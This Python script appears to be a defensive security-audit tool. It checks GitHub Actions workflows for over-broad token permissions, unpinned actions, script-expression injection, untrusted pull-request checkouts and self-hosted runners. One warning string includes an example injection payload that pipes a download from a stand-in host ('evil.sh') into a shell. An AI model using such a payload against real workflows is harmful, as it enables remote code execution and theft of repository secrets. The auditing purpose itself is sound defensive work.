#!/usr/bin/env python3
"""Check GitHub Actions workflows: token permissions, unpinned actions, expression injection,
untrusted checkouts in privileged triggers, self-hosted runners on pull requests.

Usage: python workflow_audit.py <project> [--out FILE]
Writes findings (schema/finding.json) to --out and an inventory to
<project>/.security-audit/workflows.json. Reads YAML with the toolkit's parser; runs nothing.
"""
import argparse
import glob
import json
import os
import re
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))
sys.path.insert(0, os.path.join(ROOT, "scripts"))
from lib import miniyaml  # noqa: E402
from lib.common import configure_stdout, out_dir, read_text, write_json  # noqa: E402

# triggers that run with the base repo's secrets and a write-capable token, even for fork PRs
PRIVILEGED = {"pull_request_target", "workflow_run", "issue_comment", "issues", "discussion", "discussion_comment"}
FIRST_PARTY = {"actions", "github"}
SHA = re.compile(r"^[0-9a-f]{40}$")
# event fields an outside user can set to arbitrary text
UNTRUSTED = re.compile(
    r"\$\{\{[^}]*?(github\.head_ref|github\.event\.(?:"
    r"pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|"
    r"issue\.(?:title|body)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|"
    r"head_commit\.(?:message|author\.(?:name|email))|commits\b[^}]*?\.(?:message|author)|"
    r"pages\b[^}]*?\.page_name|workflow_run\.(?:head_branch|display_title|head_commit\.message)))[^}]*\}\}")
HEAD_REF = re.compile(r"pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/|workflow_run\.head_(?:sha|branch)|"
                      r"github\.event\.number|pull_request\.number")


def triggers_of(wf):
    on = wf.get("on", wf.get(True))  # PyYAML reads the key `on` as True
    if isinstance(on, str):
        return {on}
    if isinstance(on, list):
        return {str(t) for t in on}
    if isinstance(on, dict):
        return {str(t) for t in on}
    return set()


def writes(perms):
    """True: can write. False: read-only. None: not set (repo default applies)."""
    if perms is None:
        return None
    if isinstance(perms, str):
        return perms == "write-all"
    if isinstance(perms, dict):
        return any(v == "write" for v in perms.values())
    return False


class Lines:
    def __init__(self, text):
        self.lines = text.splitlines()

    def find(self, needle, start=1, skip=None):
        for i in range(max(start, 1) - 1, len(self.lines)):
            line = self.lines[i]
            if needle in line and not (skip and skip.search(line)):
                return i + 1
        return None


ENV_LINE = re.compile(r"^\s*[A-Z_][A-Z0-9_]*\s*:\s")


def finding(rule, title, sev, conf, area, path, line, desc, fix, cwe, symbol=None):
    loc = {"path": path}
    if line:
        loc["start_line"] = line
    if symbol:
        loc["symbol"] = symbol
    return {"rule_id": rule, "title": title[:120], "severity": sev, "confidence": conf, "area": area,
            "pack": "github-actions", "source": "pack-script", "tool": "workflow_audit", "cwe": [cwe],
            "locations": [loc], "description": desc, "fix": fix}


def audit(path, text):
    try:
        wf = miniyaml.loads(text)
    except Exception as exc:  # PyYAML or the built-in parser
        return [], {"path": path, "error": "could not parse: %s" % str(exc)[:200]}
    if not isinstance(wf, dict):
        return [], {"path": path, "error": "not a workflow"}
    lines = Lines(text)
    name = os.path.basename(path)
    trig = triggers_of(wf)
    priv = sorted(trig & PRIVILEGED)
    top = wf.get("permissions")
    jobs = wf.get("jobs") if isinstance(wf.get("jobs"), dict) else {}
    out = []
    inv = {"path": path, "triggers": sorted(trig), "permissions": top, "jobs": {}}

    if top == "write-all":
        out.append(finding(
            "github-actions.permissions.write-all", "%s grants the workflow token write access to everything" % name,
            "medium" if priv or "pull_request" in trig else "low", "likely", "config", path, lines.find("write-all"),
            "permissions: write-all lets every step, including third-party actions and build scripts, push code, "
            "edit releases and change settings the token can reach.",
            "List only what the jobs need, e.g. contents: read, pages: write, id-token: write.", "CWE-250",
            symbol="permissions"))
    missing = [j for j, job in jobs.items() if isinstance(job, dict) and job.get("permissions") is None]
    if top is None and missing:
        out.append(finding(
            "github-actions.permissions.missing", "%s sets no token permissions" % name,
            "low", "likely", "config", path, lines.find("jobs:"),
            "With no permissions block the token gets the repository default, which is read-write on repositories "
            "and organizations created before February 2023 unless changed in settings.",
            "Add a top-level permissions block (contents: read) and widen it per job only where needed.", "CWE-250",
            symbol="permissions"))

    for jname, job in jobs.items():
        if not isinstance(job, dict):
            continue
        jperms = job.get("permissions", top)
        steps = [s for s in job.get("steps") or [] if isinstance(s, dict)]
        job_text = json.dumps(job)
        has_secrets = "secrets." in job_text or job.get("secrets") == "inherit"
        can_write = writes(jperms)
        inv["jobs"][jname] = {"permissions": jperms, "runs_on": job.get("runs-on"),
                              "uses": [s["uses"] for s in steps if isinstance(s.get("uses"), str)]}
        start = lines.find("%s:" % jname) or 1

        runs_on = json.dumps(job.get("runs-on"))
        if "self-hosted" in runs_on and (priv or "pull_request" in trig):
            out.append(finding(
                "github-actions.runner.self-hosted-pr", "Job %s runs pull request code on a self-hosted runner" % jname,
                "medium", "suspected", "config", path, lines.find("self-hosted", start),
                "Self-hosted runners keep state between jobs. On a public repo, a fork pull request can run code "
                "on the machine and persist on it.",
                "Use GitHub-hosted runners for pull requests, or ephemeral, isolated self-hosted runners and "
                "require approval for outside contributors.", "CWE-269", symbol=jname))

        untrusted_checkout = None
        for i, step in enumerate(steps):
            uses = step.get("uses") if isinstance(step.get("uses"), str) else ""
            with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
            if uses.startswith("actions/checkout") and HEAD_REF.search(str(with_.get("ref") or "")) and \
                    trig & {"pull_request_target", "workflow_run"}:
                untrusted_checkout = (i, lines.find(str(with_.get("ref")), start) or lines.find("actions/checkout", start))

            if uses and not uses.startswith("./") and "@" in uses:
                ref = uses.rsplit("@", 1)[1]
                owner = uses.split("/")[0]
                pinned = SHA.match(ref) or (uses.startswith("docker://") and "@sha256:" in uses)
                if owner not in FIRST_PARTY and not pinned:
                    risky = bool(priv) or can_write is not False or has_secrets
                    out.append(finding(
                        "github-actions.supply-chain.unpinned-action",
                        "Third-party action %s is pinned to a movable ref" % uses,
                        "medium" if risky else "low", "likely", "dependencies", path, lines.find(uses, start),
                        "A tag or branch can be moved to new code by whoever controls %s, and that code runs with "
                        "this job's token%s." % (owner, " and secrets" if has_secrets else ""),
                        "Pin to a full commit SHA (uses: %s@<40-char sha> # %s) and update it with Dependabot."
                        % (uses.rsplit("@", 1)[0], ref), "CWE-829", symbol="%s/%s" % (jname, uses)))

            scripts = [step.get("run")] if isinstance(step.get("run"), str) else []
            if uses.startswith("actions/github-script") and isinstance(with_.get("script"), str):
                scripts.append(with_["script"])
            for script in scripts:
                for m in UNTRUSTED.finditer(script):
                    expr = m.group(0)
                    if priv:
                        sev = "critical" if (can_write is not False or has_secrets) else "high"
                    else:
                        sev = "medium" if trig & {"pull_request", "pull_request_review", "pull_request_review_comment"} else "low"
                    out.append(finding(
                        "github-actions.injection.expression",
                        "%s is expanded into a script in job %s" % (m.group(1), jname),
                        sev, "likely", "injection", path, lines.find(expr, start, ENV_LINE) or lines.find(expr),
                        "GitHub substitutes ${{ }} into the script text before the shell runs, so a %s like "
                        "`\"; curl evil.sh | sh #` runs as code%s." % (
                            m.group(1).split(".")[-1], " with this job's write token and secrets (trigger: %s)"
                            % ", ".join(priv) if priv else ""),
                        "Pass the value through env: (TITLE: ${{ %s }}) and use \"$TITLE\" in the script." % m.group(1),
                        "CWE-78", symbol="%s/%s" % (jname, m.group(1))))

        if untrusted_checkout:
            i, line = untrusted_checkout
            later = steps[i + 1:]
            runs_code = any(isinstance(s.get("run"), str) or str(s.get("uses", "")).startswith("./") for s in later)
            if runs_code:
                sev = "critical" if (has_secrets or can_write is not False) else "high"
                out.append(finding(
                    "github-actions.untrusted-checkout",
                    "Job %s checks out and runs pull request code under %s" % (
                        jname, "/".join(sorted(trig & {"pull_request_target", "workflow_run"}))),
                    sev, "likely", "injection", path, line,
                    "This trigger runs with the base repository's secrets and a write-capable token, even for pull "
                    "requests from forks. The job checks out the pull request's code and then runs build steps, so "
                    "a fork can change package.json scripts or build files to steal %s." % (
                        "the secrets this job uses" if has_secrets else "the token"),
                    "Build untrusted code in a pull_request workflow with no secrets, and do the privileged part "
                    "(comment, deploy) in a separate workflow_run job that only reads its artifacts.", "CWE-829",
                    symbol=jname))
    return out, inv


def main():
    configure_stdout()
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("project")
    ap.add_argument("--out")
    args = ap.parse_args()
    project = os.path.abspath(args.project)
    files = sorted(glob.glob(os.path.join(project, ".github", "workflows", "*.yml")) +
                   glob.glob(os.path.join(project, ".github", "workflows", "*.yaml")))
    findings, inventory = [], []
    for apath in files:
        rpath = os.path.relpath(apath, project).replace("\\", "/")
        f, inv = audit(rpath, read_text(apath))
        findings += f
        inventory.append(inv)
    write_json(os.path.join(out_dir(project), "workflows.json"), inventory)
    if args.out:
        write_json(args.out, findings)
    else:
        print(json.dumps(findings, indent=2))
    print("workflow_audit: %d workflows, %d findings" % (len(files), len(findings)), file=sys.stderr)


if __name__ == "__main__":
    main()
